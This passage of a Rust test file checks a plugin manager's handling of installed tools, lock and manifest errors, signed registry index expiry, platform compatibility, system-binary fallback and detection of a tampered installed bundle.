    // Adding `goatty-test-needed-tool-xyz` (0755) and an executable `nonexec-tool` (0755) later
    // in `shell.path` makes both available (earlier 0644 `nonexec-tool` in `env_bin` is skipped).
    let custom_bin = w.tmp.path().join("custom-bin");
    std::fs::create_dir_all(&custom_bin).unwrap();
    let tool = custom_bin.join("goatty-test-needed-tool-xyz");
    std::fs::write(&tool, "#!/bin/sh\n").unwrap();
    let fallback_exec = custom_bin.join("nonexec-tool");
    std::fs::write(&fallback_exec, "#!/bin/sh\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&tool, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(&fallback_exec, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    settings.shell.path.push(custom_bin.to_string_lossy().into_owned());
    let cat = p.catalog_with_env_path(false, &settings, Some(&env_path));
    let inst = installed(&cat).into_iter().find(|i| i.id == "cmd-test").unwrap();
    assert_eq!(inst.unavailable_commands, ["fn-z", "external-sudo"]);
    assert_eq!(
        crate::snippets::find_in(&format!("{}:{}", env_bin.display(), custom_bin.display()), "nonexec-tool").as_deref(),
        Some(fallback_exec.as_path())
    );
}

#[test]
fn installed_reports_lock_and_manifest_issues_without_hiding_valid_entries() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();

    // Missing lock is a valid empty user-installed inventory with no issues.
    let (entries, issues) = p.installed_with_env_path(&settings, Some(""));
    assert!(issues.is_empty(), "{issues:?}");
    assert!(entries.iter().all(|e| e.builtin));

    // Install a valid local plugin, then add a broken manifest entry in a second plugin
    // and verify valid entries survive alongside the reported manifest error.
    let dir = w.tmp.path().join("good-plugin");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("plugin.toml"),
        "schema = 1\nid = \"good-plugin\"\nname = \"Good\"\nversion = \"1.0.0\"\nsummary = \"Good\"\npublisher = \"tests\"\n",
    )
    .unwrap();
    let c = Candidate::local(&dir).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    p.install(&c, &plan.digest, &settings).unwrap();

    let broken_dir = w.dirs.installed_dir().join("broken-plugin");
    std::fs::create_dir_all(&broken_dir).unwrap();
    std::fs::write(broken_dir.join("plugin.toml"), "not valid toml [").unwrap();
    let lock_path = w.dirs.installed_dir().join("lock.json");
    let mut lock: Lock = serde_json::from_slice(&std::fs::read(&lock_path).unwrap()).unwrap();
    lock.plugins.insert(
        "broken-plugin".into(),
        crate::plugins::lock::Entry {
            version: "1.0.0".into(),
            source: "local".into(),
            path: None,
            verified: true,
            files: BTreeMap::new(),
            packages: vec![],
            permissions: vec![],
            digest: "sha256:0".into(),
            installed: 0,
            dependency: false,
        },
    );
    lock.save(&w.dirs).unwrap();

    let (entries, issues) = p.installed_with_env_path(&settings, Some(""));
    assert!(entries.iter().any(|e| e.id == "good-plugin"));
    assert!(entries.iter().all(|e| e.id != "broken-plugin"));
    assert_eq!(issues.len(), 1, "{issues:?}");

    // An unreadable/corrupt lock.json reports its error while still returning builtins.
    std::fs::write(&lock_path, "{broken json").unwrap();
    let (entries, issues) = p.installed_with_env_path(&settings, Some(""));
    assert!(entries.iter().all(|e| e.builtin));
    assert!(!entries.is_empty());
    assert!(issues.iter().any(|i| i.contains("installed/lock.json")), "{issues:?}");
}

/// An index past its `expires` (#100) still works, with a warning in the
/// catalog's issues; a re-published one clears it.
#[test]
fn an_expired_index_warns_but_keeps_working() {
    let w = world();
    let reg = w.tmp.path().join("registry");
    let key = ed25519_dalek::SigningKey::from_bytes(&[42; 32]);
    let path = reg.join(goatty_plugin::index::INDEX);
    let mut index: goatty_plugin::index::Index = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    index.expires = Some(now() - 3 * 24 * 60 * 60);
    std::fs::write(&path, index.to_bytes()).unwrap();
    goatty_plugin::index::sign_dir(&reg, &key).unwrap();

    let settings = HostSettings::default();
    let cat = w.plugins().catalog(true, &settings);
    assert!(cat.available.iter().any(|a| a.id == "demo"), "the expired index is still used");
    let warning = cat.issues.iter().find(|i| i.contains("expired")).expect("an expiry warning");
    assert!(warning.starts_with("registry test: its index expired 3 days ago"), "{warning}");

    // Re-published: renewed (new sequence and expiry), and the warning is gone.
    super::registry::tests::publish(&reg, &key);
    let cat = w.plugins().catalog(true, &settings);
    assert!(!cat.issues.iter().any(|i| i.contains("expired")), "{:?}", cat.issues);
    assert_eq!(cat.registries[0].sequence, Some(2));
}

/// Parts limited to another OS stay out of what this host renders, plans
/// and hands to clients; their stored values stay without an issue (#333).
#[test]
fn hosts_use_their_platforms_part_and_link_applets() {
    let w = world();
    let p = w.plugins();
    let dir = w.tmp.path().join("multi");
    std::fs::create_dir_all(&dir).unwrap();
    let text = std::fs::read_to_string(w.tmp.path().join("registry/plugins/demo/1.0.0/plugin.toml")).unwrap();
    let text = text.replace("bin = [\"demo\"]", "bin = [\"demo\"]\napplets = [\"dm\"]").replace(
        "[permissions]",
        "[compat]\nos = [\"linux\", \"macos\", \"windows\"]\nshells = [\"zsh\", \"powershell\"]\n\n\
         [[setting]]\nid = \"win_only\"\nlabel = \"Windows only\"\ntype = \"bool\"\ndefault = true\nos = [\"windows\"]\n\n\
         [[setting]]\nid = \"dirs\"\nlabel = \"Dirs\"\ntype = \"list\"\nseparator = \"path\"\ndefault = [\"/a\", \"/b\"]\n\n\
         [[env]]\nname = \"DEMO_WIN\"\nvalue = \"1\"\nwhen = \"win_only\"\n\n\
         [[env]]\nname = \"DEMO_DIRS\"\nvalue = \"{dirs}\"\n\n\
         [[env]]\nname = \"DEMO_PS\"\nvalue = \"1\"\nshells = [\"powershell\"]\n\n\
         [permissions]",
    );
    std::fs::write(dir.join("plugin.toml"), text).unwrap();
    let mut settings = HostSettings::default();
    settings
        .plugins
        .insert("demo".into(), PluginConfig { settings: BTreeMap::from([("win_only".into(), false.into())]), ..Default::default() });

    let c = Candidate::local(&dir).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    assert_eq!(plan.downloads[0].bins, ["demo", "dm"]);
    assert_eq!(plan.env.iter().filter(|e| e.starts_with("DEMO_")).count(), 1, "{:?}", plan.env);
    assert!(plan.env.iter().any(|e| e.starts_with("DEMO_DIRS=/a:/b")), "{:?}", plan.env);
    p.install(&c, &plan.digest, &settings).unwrap();
    let bin = w.dirs.bin_dir();
    assert_eq!(std::fs::read_link(bin.join("dm")).unwrap(), std::fs::read_link(bin.join("demo")).unwrap());
    assert_eq!(Lock::load(&w.dirs).unwrap().plugins["demo"].packages[0].bins, ["demo", "dm"]);

    let (active, issues) = active(&w.dirs, &settings);
    assert!(issues.is_empty(), "the Windows setting's value isn't a problem here: {issues:?}");
    let a = active.iter().find(|a| a.manifest.id == "demo").unwrap();
    assert!(a.manifest.setting("win_only").is_none());
    assert_eq!(a.manifest.env.iter().map(|e| e.name.as_str()).collect::<Vec<_>>(), ["DEMO_DIRS"]);

    let cat = p.catalog(false, &settings);
    let i = installed(&cat).into_iter().find(|i| i.id == "demo").unwrap();
    assert!(i.manifest.setting("win_only").is_none() && i.manifest.setting("dirs").is_some());
    assert!(i.manifest.packages[0].applets.is_empty(), "older clients can't read applets");
    assert!(!serde_json::to_string(&i.manifest).unwrap().contains("\"os\":[\"windows\"]"));

    p.uninstall("demo").unwrap();
    assert!(bin.join("dm").symlink_metadata().is_err() && bin.join("demo").symlink_metadata().is_err());
}

/// The catalog says which plugins aren't for this host, from the index, and
/// the shared settings of one aren't an issue here (#333).
#[test]
fn the_catalog_marks_plugins_for_other_platforms() {
    let tmp = tempfile::tempdir().unwrap();
    let dirs = Dirs::under(&tmp.path().join("host"));
    let manifest = |id: &str, compat: &str| {
        format!(
            "schema = 1\nid = \"{id}\"\nname = \"{id}\"\nversion = \"1.0.0\"\nsummary = \"x\"\npublisher = \"tests\"\n\n[compat]\n{compat}\n\n\
             [[snippet]]\nid = \"hi\"\ntitle = \"Say hi\"\nline = \"echo hi\"\n"
        )
    };
    let reg = tmp.path().join("registry");
    let (win, ps, both) = (
        manifest("winonly", "os = [\"windows\"]"),
        manifest("psonly", "shells = [\"powershell\"]"),
        manifest("both", "shells = [\"zsh\", \"powershell\"]"),
    );
    let (public, _) = make_registry(&reg, &[("winonly", "1.0.0", &win, &[]), ("psonly", "1.0.0", &ps, &[]), ("both", "1.0.0", &both, &[])]);
    let fetch = Fixed(BTreeMap::new());
    let sources = vec![Source { name: "test".into(), url: reg.to_string_lossy().into_owned(), keys: vec![public], builtin: true }];
    let p = Plugins { dirs: &dirs, fetch: &fetch, builtin: &sources };
    let mut settings = HostSettings::default();
    settings.plugins.insert("winonly".into(), PluginConfig::default());
    settings.plugins.insert("both".into(), PluginConfig::default());
    let cat = p.catalog(true, &settings);
    let why = |id: &str| cat.available.iter().find(|a| a.id == id).unwrap().incompatible.clone();
    assert_eq!(why("winonly").as_deref(), Some("supports windows only"));
    assert!(why("psonly").unwrap().contains("integrates with powershell only"));
    assert_eq!(why("both"), None);
    assert!(!cat.issues.iter().any(|i| i.starts_with("plugins.winonly")), "{:?}", cat.issues);
    assert!(cat.issues.iter().any(|i| i.starts_with("plugins.both: not installed")), "{:?}", cat.issues);
    // The same from the stored snapshots alone (the host's settings check).
    assert_eq!(p.not_for_this_host().into_iter().collect::<Vec<_>>(), ["psonly", "winonly"]);
    assert_eq!(p.incompatible("winonly", "1.0.0").as_deref(), Some("supports windows only"));
    assert_eq!(p.incompatible("both", "1.0.0"), None);
    assert_eq!(p.incompatible("winonly", "9.9.9"), None, "a version no registry has");

    // An index built before goatty wrote `os`/`shells` (the official one,
    // #381): the stored manifest decides, so a shared Windows-only plugin
    // isn't tried (and failed) on this host.
    let mut snap = registry::load(&dirs, &sources[0]).unwrap().unwrap();
    for e in snap.index.plugins.values_mut() {
        for v in e.versions.values_mut() {
            v.os.clear();
            v.shells.clear();
        }
    }
    let old = |id: &str| {
        let ver = &snap.index.plugins[id].versions["1.0.0"];
        super::snapshot_incompatible(&dirs, &snap, id, "1.0.0", ver, &goatty_plugin::current_target(), Some(""))
    };
    assert_eq!(old("winonly").as_deref(), Some("supports windows only"));
    assert!(old("psonly").unwrap().contains("integrates with powershell only"), "{:?}", old("psonly"));
    assert_eq!(old("both"), None);
}

/// A plugin that names this host's OS in `compat.os` but has no build for it
/// (registry eza on macOS, #412) takes the system copy: until there is one
/// the catalog says to use the package manager, and the plan refuses.
#[test]
fn a_plugin_without_a_build_here_takes_the_system_copy() {
    let tmp = tempfile::tempdir().unwrap();
    let dirs = Dirs::under(&tmp.path().join("host"));
    let target = goatty_plugin::current_target();
    let host_os = manifest::Platform::host().os;
    // A build for some other Linux, never this host's (nor its fallback).
    let other = if target == "riscv64-linux" { "arm-linux" } else { "riscv64-linux" };
    let os = if host_os == "linux" { "\"linux\"".to_owned() } else { format!("\"linux\", \"{host_os}\"") };
    let text = format!(
        "schema = 1\nid = \"sysonly\"\nname = \"Sysonly\"\nversion = \"1.0.0\"\nsummary = \"x\"\npublisher = \"tests\"\n\n\
         [compat]\nos = [{os}]\nshells = [\"zsh\", \"powershell\"]\n\n\
         [[package]]\nid = \"sysonly\"\nversion = \"1.0\"\nbin = [\"goatty-test-sysonly-xyz\"]\n\
         [[package.asset]]\ntarget = \"{other}\"\nurl = \"https://example.com/sysonly.tar.gz\"\nsha256 = \"{}\"\nsize = 10\n\n\
         [permissions]\nbinaries = \"sysonly is the program this plugin is about\"\n",
        "a".repeat(64)
    );
    let reg = tmp.path().join("registry");
    let (public, _) = make_registry(&reg, &[("sysonly", "1.0.0", &text, &[])]);
    let fetch = Fixed(BTreeMap::new());
    let sources = vec![Source { name: "test".into(), url: reg.to_string_lossy().into_owned(), keys: vec![public], builtin: true }];
    let p = Plugins { dirs: &dirs, fetch: &fetch, builtin: &sources };
    let settings = HostSettings::default();

    let cat = p.catalog_with_env_path(true, &settings, Some(""));
    let why = cat.available.iter().find(|a| a.id == "sysonly").unwrap().incompatible.clone().unwrap();
    assert_eq!(why, format!("no build for {target}: install sysonly with your package manager"));
    assert!(p.not_for_this_host().contains("sysonly"));
    assert!(p.incompatible("sysonly", "1.0.0").is_some());
    let c = p.find("sysonly", None).unwrap();
    assert!(p.plan(&c, &settings).unwrap_err().to_string().contains("install it with your package manager"));

    // Once the program is on PATH, it's installable (the plan would use that copy).
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let sys = tmp.path().join("sysbin");
        std::fs::create_dir_all(&sys).unwrap();
        let exe = sys.join("goatty-test-sysonly-xyz");
        std::fs::write(&exe, "#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).unwrap();
        let cat = p.catalog_with_env_path(false, &settings, Some(sys.to_str().unwrap()));
        assert_eq!(cat.available.iter().find(|a| a.id == "sysonly").unwrap().incompatible, None);
    }
}

/// Removing a system binary that an installed registry plugin previously used
/// transitions the package to `PackageState::Missing`, and reinstalling at the
/// installed version downloads goatty's managed copy and updates the lock (#340).
#[test]
fn missing_system_binary_recovers_into_managed_copy_and_falls_back_to_lock() {
    let w = world();
    let p = w.plugins();
    let settings = HostSettings::default();

    // Install `demo` normally, then simulate an install that originally used a
    // system binary (no managed `tools/` or `bin/` copy, `system: Some(...)` in lock).
    let c = p.find("demo", None).unwrap();
    let plan = p.plan(&c, &settings).unwrap();
    p.install(&c, &plan.digest, &settings).unwrap();
    install::uninstall_package("demo", &["demo".into()], &w.dirs).unwrap();
    let mut lock = Lock::load(&w.dirs).unwrap();
    lock.plugins.get_mut("demo").unwrap().packages[0].system = Some("/usr/local/bin/demo".into());
    lock.save(&w.dirs).unwrap();

    // Without the system binary on PATH, the catalog reports `PackageState::Missing`.
    let cat = p.catalog_with_env_path(false, &settings, Some(""));
    let inst = installed(&cat).into_iter().find(|i| i.id == "demo").unwrap();
    assert_eq!(inst.packages[0].state, PackageState::Missing);
    assert!(inst.packages[0].available);
    assert!(inst.packages[0].needs_install());

    // Planning at the installed version needs no new review for a verified
    // registry plugin whose manifest and checksums are unchanged.
    let same = p.find("demo", Some("1.0.0")).unwrap();
    let repair_plan = p.plan(&same, &settings).unwrap();
    assert_eq!(repair_plan.replaces.as_deref(), Some("1.0.0"));
    assert!(repair_plan.downloads[0].fetches());
    let changes = repair_plan.changes().expect("same-version plan compares against installed");
    assert!(!changes.needs_review(), "{:?}", changes.review_reasons());

    // Installing restores the managed binary and clears `system` in lock.json so
    // uninstalling later removes goatty's copy cleanly.
    p.install(&same, &repair_plan.digest, &settings).unwrap();
    assert!(w.dirs.bin_dir().join("demo").is_file());
    let lock = Lock::load(&w.dirs).unwrap();
    assert_eq!(lock.plugins["demo"].packages[0].system, None);
    let cat = p.catalog_with_env_path(false, &settings, Some(""));
    let inst = installed(&cat).into_iter().find(|i| i.id == "demo").unwrap();
    assert_eq!(inst.packages[0].state, PackageState::Managed { version: "2.0".into() });

    // Even when no registry offers the installed version (e.g. registry removed
    // or local plugin), `find(id, Some(installed_version))` falls back to the
    // verified installed bundle.
    let no_regs = Plugins { dirs: &w.dirs, fetch: &w.fetch, builtin: &[] };
    let from_lock = no_regs.find("demo", Some("1.0.0")).unwrap();
    assert_eq!(from_lock.manifest.id, "demo");
    assert!(from_lock.verified);
    assert!(no_regs.find("demo", Some("9.9.9")).is_err(), "other versions do not fall back");
    assert!(no_regs.find("demo", None).is_err(), "unversioned find still requires a registry");

    // Tampering with the installed bundle causes the lock fallback to fail.
    std::fs::write(lock::bundle_dir(&w.dirs, "demo").join("plugin.toml"), "tampered\n").unwrap();
    let err = no_regs.find("demo", Some("1.0.0")).unwrap_err();
    assert!(format!("{err:#}").contains("changed after it was installed"), "{err:#}");
}

/// A registry's showcase reaches the catalog, verified, and the install
/// plan stays the same (#537).
#[test]
fn catalog_carries_the_showcase() {
    let w = world();
    let settings = HostSettings::default();
    let p = w.plugins();
    let before = p.catalog(true, &settings);
    let demo = before.available.iter().find(|a| a.id == "demo").unwrap();
    assert_eq!((demo.group.as_deref(), demo.showcase.as_ref()), (None, None));
    let plan_before = p.plan(&p.find("demo", None).unwrap(), &settings).unwrap();

    let reg = w.tmp.path().join("registry");
    let text = "group = \"files\"\n\n[[example]]\ntype = \"d --loud\"\ndoes = \"a demo\"\noutput = \"<green>ok</green>\"\n";
    std::fs::write(reg.join("plugins/demo").join(goatty_plugin::showcase::FILE), text).unwrap();
    super::registry::tests::publish(&reg, &ed25519_dalek::SigningKey::from_bytes(&[42; 32]));

    let cat = p.catalog(true, &settings);
    let demo = cat.available.iter().find(|a| a.id == "demo").unwrap();
    assert_eq!(demo.group.as_deref(), Some("files"));
    let s = demo.showcase.as_ref().expect("the showcase came along");
    assert_eq!(s.trigger(), Some("d"));
    assert_eq!(s.examples[0].output_lines()[0][0].style.color, Some(2));
    // Read again from the stored copy (no refresh).
    assert_eq!(p.catalog(false, &settings).available.iter().find(|a| a.id == "demo").unwrap().showcase.as_ref(), Some(s));
    let plan = p.plan(&p.find("demo", None).unwrap(), &settings).unwrap();
    assert_eq!(plan.digest, plan_before.digest, "a showcase never changes the plan");
}
